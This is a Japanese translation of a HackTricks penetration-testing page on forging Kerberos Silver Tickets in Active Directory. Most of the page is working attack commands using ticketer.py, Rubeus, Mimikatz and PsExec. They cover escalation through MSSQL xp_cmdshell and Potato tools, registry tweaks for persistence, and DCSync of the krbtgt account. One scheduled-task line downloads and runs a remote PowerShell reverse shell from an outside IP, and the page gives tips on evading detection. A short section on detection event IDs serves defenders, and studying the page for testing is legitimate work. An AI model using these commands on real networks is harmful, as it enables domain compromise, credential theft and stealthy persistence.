# <span class="translation-source-anchor" id="silver-ticket"></span>シルバーチケット

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="silver-ticket-1"></span>Silverチケット

**Silver Ticket**攻撃では、Active Directory（AD）環境におけるサービスチケットの悪用が行われます。この手法では、コンピューターアカウントなどの**サービスアカウントのNTLMハッシュを取得**し、それを使ってTicket Granting Service（TGS）チケットを偽造します。この偽造チケットを使うと、攻撃者はネットワーク上の特定のサービスにアクセスし、**任意のユーザーになりすます**ことができます。通常は管理者権限の取得を狙います。チケットの偽造にはAESキーを使うほうが安全で、検出されにくいとされています。<sup>[[1]](#references)[[2]](#references)</sup>

> [!WARNING]
> Silver Ticketは、krbtgtアカウントではなく**サービスアカウントのハッシュ**だけが必要なため、Golden Ticketより検出されにくいです。ただし、標的とする特定のサービスに用途が限られます。さらに、ユーザーのパスワードを盗むだけでなく。
また、**SPNが設定されたアカウントのパスワード**を侵害すれば、そのパスワードを使って、そのサービスに対して任意のユーザーになりすますSilver Ticketを作成できます。

### <span class="translation-source-anchor" id="modern-kerberos-changes-aes-only-domains"></span>最新のKerberosの変更（AESのみのドメイン）

- **2022年11月8日（KB5021131）** 以降のWindows更新プログラムでは、可能な場合、サービスチケットで**AESセッションキー**が既定で使用され、RC4は段階的に廃止されます。2026年半ばまでに、ドメインコントローラーではRC4が**既定で無効化**される見込みです。そのため、Silver TicketでNTLM/RC4ハッシュに依存すると、`KRB_AP_ERR_MODIFIED`エラーが発生するケースが増えています。対象のサービスアカウントから、必ず**AESキー**（`aes256-cts-hmac-sha1-96` / `aes128-cts-hmac-sha1-96`）を抽出してください。<sup>[[5]](#references)</sup>
- サービスアカウントの`msDS-SupportedEncryptionTypes`がAESに制限されている場合は、`/aes256`または`-aesKey`を使って偽造する必要があります。NTLMハッシュを持っていても、RC4（`/rc4`または`-nthash`）は機能しません。<sup>[[6]](#references)</sup>
- gMSAアカウントとコンピューターアカウントは30日ごとにキーがローテーションされます。偽造する前に、LSASS、Secretsdump/NTDS、またはDCsyncから**現在のAESキー**をダンプしてください。
- OPSEC：ツールではチケットの有効期間が既定で**10年**に設定されていることがよくあります。不自然な有効期間による検出を避けるため、現実的な長さ（例：`-duration 600`分）を設定してください。<sup>[[6]](#references)</sup>

チケットの作成には、オペレーティングシステムに応じて異なるツールを使用します。

### <span class="translation-source-anchor" id="on-linux"></span>Linuxの場合

```bash
# Forge with AES instead of RC4 (supports gMSA/machine accounts)
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn <SERVICE_PRINCIPAL_NAME> <USER>
# or read key directly from a keytab (useful when only keytab is obtained)
python ticketer.py -keytab service.keytab -spn <SPN> -domain <DOMAIN> -domain-sid <DOMAIN_SID> <USER>

# shorten validity for stealth
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn cifs/<HOST_FQDN> -duration 480 <USER>

export KRB5CCNAME=/root/impacket-examples/<TICKET_NAME>.ccache
python psexec.py <DOMAIN>/<USER>@<TARGET> -k -no-pass
```

### <span class="translation-source-anchor" id="on-windows"></span>Windowsの場合

```bash
# Using Rubeus to request a service ticket and inject (works when you already have a TGT)
# /ldap option is used to get domain data automatically
rubeus.exe asktgs /user:<USER> [/aes256:<HASH> /aes128:<HASH> /rc4:<HASH>] \
  /domain:<DOMAIN> /ldap /service:cifs/<TARGET_FQDN> /ptt /nowrap /printcmd

# Forging the ticket directly with Mimikatz (silver ticket => /service + /target)
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /aes256:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"
# RC4 still works only if the DC and service accept RC4
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /rc4:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"

# Inject an already forged kirbi
mimikatz.exe "kerberos::ptt <TICKET_FILE>"
.\Rubeus.exe ptt /ticket:<TICKET_FILE>

# Obtain a shell
.\PsExec.exe -accepteula \\<TARGET> cmd
```

被害者のファイルシステムにアクセスする際の一般的な標的としてCIFSサービスが挙げられますが、HOSTやRPCSSなどのサービスも、タスクの実行やWMIクエリに悪用できます。

### <span class="translation-source-anchor" id="example-mssql-service-mssqlsvc--potato-to-system"></span>例：MSSQLサービス（MSSQLSvc）とPotatoを使ってSYSTEM権限を取得

**登録済みの正確なSQLサービスSPN**を所有するアカウントのNTLMハッシュ（またはAESキー）があれば、偽造したサービスチケットがそのサービスに受け入れられる可能性があります。チケット内のサービスクラスとホスト名は、実際のSPNと一致している必要があります。すべてのインストールで`MSSQLSvc/`が使われているとは限りません。また、指定するユーザーIDは、`xp_cmdshell`を有効化して実行するために必要な権限を持つSQLログインに対応している必要があります。成功した `xp_cmdshell` コマンドは、SQL サービスプロセスの ID（または sysadmin 以外の呼び出し元向けに構成されたプロキシ）で実行されます。別の Potato 経路を検討する前に、その **プロセストークン** で `SeImpersonatePrivilege` が有効になっているか確認してください。サービス構成や SPN だけでは、その証明にはなりません。<sup>[[4]](#references)</sup>

```bash
# Forge a silver ticket for MSSQLSvc (AES example)
python ticketer.py -aesKey <SQLSVC_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn MSSQLSvc/<host.fqdn>:1433 administrator
export KRB5CCNAME=$PWD/administrator.ccache

# Connect to SQL using Kerberos and run commands via xp_cmdshell
impacket-mssqlclient -k -no-pass <DOMAIN>/administrator@<host.fqdn>:1433 \
  -q "EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'"
```

- 結果として得られたコンテキストに SeImpersonatePrivilege がある場合（サービスアカウントではよくあります）、Potato の亜種を使って SYSTEM を取得します。

```bash
# On the target host (via xp_cmdshell or interactive), run e.g. PrintSpoofer/GodPotato
PrintSpoofer.exe -c "cmd /c whoami"
# or
GodPotato -cmd "cmd /c whoami"
```

MSSQL の悪用と xp_cmdshell の有効化についての詳細：

{{#ref}}
abusing-ad-mssql.md
{{#endref}}

Potato 手法の概要：

{{#ref}}
../windows-local-privilege-escalation/roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="available-services"></span>利用可能なサービス

| サービスタイプ                               | サービスの Silver Ticket                                                     |
| ------------------------------------------ | -------------------------------------------------------------------------- |
| WMI                                        | <p>ホスト</p><p>RPCSS</p>                                                    |
| PowerShell リモーティング                        | <p>HOST</p><p>HTTP</p><p>OS によっては、こちらも使用します：</p><p>WSMAN</p><p>RPCSS</p> |
| WinRM                                      | <p>HOST</p><p>HTTP</p><p>場合によっては、次を要求するだけで済みます：WINRM</p> |
| スケジュールされたタスク                            | ホスト                                                                       |
| Windows ファイル共有（psexec も含む）            | CIFS                                                                       |
| DCSync を含む LDAP 操作           | LDAP                                                                       |
| Windows リモートサーバー管理ツール | <p>RPCSS</p><p>LDAP</p><p>CIFS</p>                                         |
| Golden Ticket                             | krbtgt                                                                     |

**Rubeus**を使用すると、パラメーターを指定してこれらのチケットを**すべて要求**できます:

- `/altservice:host,RPCSS,http,wsman,cifs,ldap,krbtgt,winrm`

### <span class="translation-source-anchor" id="silver-tickets-event-ids"></span>Silver Ticket のイベント ID

- 4624：アカウントのログオン
- 4634: アカウントのログオフ
- 4672：管理者のログオン
- 同じクライアント／サービスについて、**DC 上に先行する 4768/4769 がないこと**は、偽造された TGS がサービスに直接提示されたことを示す一般的な兆候です。
- チケットの有効期間が異常に長い場合や、予期しない暗号化の種類（ドメインで AES が強制されているのに RC4 が使われている場合）も、4769/4624 のデータで目立ちます。

## <span class="translation-source-anchor" id="persistence"></span>永続化

マシンが 30 日ごとにパスワードを変更しないようにするには、`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\DisablePasswordChange = 1`を設定します。または`HKLM\SYSTEM\CurrentControlSet\Services\NetLogon\Parameters\MaximumPasswordAge`を設定してもかまいません マシンのパスワードを変更する間隔を指定するため、30 日より大きな値に設定します。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-service-tickets"></span>サービスチケットの悪用

以下の例では、管理者アカウントになりすましてチケットを取得したものとします。

### CIFS

このチケットを使うと、**SMB**経由で`C$`および`ADMIN$`フォルダーにアクセスし（公開されている場合）、次のような操作でリモートファイルシステムの一部にファイルをコピーできます:

```bash
dir \\vulnerable.computer\C$
dir \\vulnerable.computer\ADMIN$
copy afile.txt \\vulnerable.computer\C$\Windows\Temp
```

また、**psexec**を使用して、ホスト上でシェルを取得したり、任意のコマンドを実行したりすることもできます:


{{#ref}}
../lateral-movement/psexec-and-winexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host"></span>ホスト

この権限を使うと、リモートコンピューター上にスケジュールされたタスクを作成し、任意のコマンドを実行できます:

```bash
#Check you have permissions to use schtasks over a remote server
schtasks /S some.vuln.pc
#Create scheduled task, first for exe execution, second for powershell reverse shell download
schtasks /create /S some.vuln.pc /SC weekly /RU "NT Authority\System" /TN "SomeTaskName" /TR "C:\path\to\executable.exe"
schtasks /create /S some.vuln.pc /SC Weekly /RU "NT Authority\SYSTEM" /TN "SomeTaskName" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"
#Check it was successfully created
schtasks /query /S some.vuln.pc
#Run created schtask now
schtasks /Run /S mcorp-dc.moneycorp.local /TN "SomeTaskName"
```

### <span class="translation-source-anchor" id="host--rpcss"></span>ホスト + RPCSS

これらのチケットを使うと、**被害者のシステム上で WMI を実行**できます:

```bash
#Check you have enough privileges
Invoke-WmiMethod -class win32_operatingsystem -ComputerName remote.computer.local
#Execute code
Invoke-WmiMethod win32_process -ComputerName $Computer -name create -argumentlist "$RunCommand"

#You can also use wmic
wmic remote.computer.local list full /format:list
```

**wmiexec の詳細**については、次のページを参照してください:


{{#ref}}
../lateral-movement/wmiexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host--wsman-winrm"></span>ホスト + WSMAN（WINRM）

コンピューターへの winrm アクセス権があれば、**そのコンピューターにアクセス**し、PowerShell を起動することもできます:

```bash
New-PSSession -Name PSC -ComputerName the.computer.name; Enter-PSSession PSC
```

winrm を使ってリモートホストに接続する**その他の方法**については、次のページを参照してください:


{{#ref}}
../lateral-movement/winrm.md
{{#endref}}

> [!WARNING]
> リモートコンピューターにアクセスするには、**winrm が有効で、接続を受け付けている必要があります**。

### LDAP

この特権を使うと、**DCSync**でDCデータベースをダンプできます：

```
mimikatz(commandline) # lsadump::dcsync /dc:pcdc.domain.local /domain:domain.local /user:krbtgt
```

**DCSyncの詳細はこちら**のページをご覧ください：


{{#ref}}
dcsync.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Kerberos：Silver Tickets - ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-silver-tickets)
- [2] [Kerberos（II）：Kerberosを攻撃する方法 - Tarlogic](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [3] [マシンアカウントのパスワード処理 - Microsoft Tech Community](https://techcommunity.microsoft.com/blog/askds/machine-account-password-process/396027)
- [4] [HTB Sendai – 0xdf：Silver Ticket + Potatoの手順](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [5] [KB5021131 Kerberosの強化とRC4の廃止](https://support.microsoft.com/en-us/topic/kb5021131-how-to-manage-the-kerberos-protocol-changes-related-to-cve-2022-37966-fd837ac3-cdec-4e76-a6ec-86e67501407d)
- [6] [Impacket ticketer.pyの現在のオプション（AES/keytab/期間）](https://kb.offsec.nl/tools/framework/impacket/ticketer-py/)

{{#include ../../banners/hacktricks-training.md}}
